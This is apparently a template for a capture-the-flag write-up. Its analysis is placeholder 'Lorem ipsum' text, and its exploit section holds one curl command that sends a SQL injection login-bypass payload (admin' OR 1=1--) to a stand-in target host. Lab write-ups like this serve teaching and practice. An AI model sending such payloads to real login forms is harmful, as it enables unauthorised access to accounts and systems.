---
title: Example
ctf: CTF 2026
category: Pwn
difficulty: Easy
date: 2026-12-04
---

## Analysis

Lorem ipsum

## Exploit

```bash
curl -X POST [https://target.example/login](https://target.example/login) -d "user=admin' OR 1=1--&pass=x"
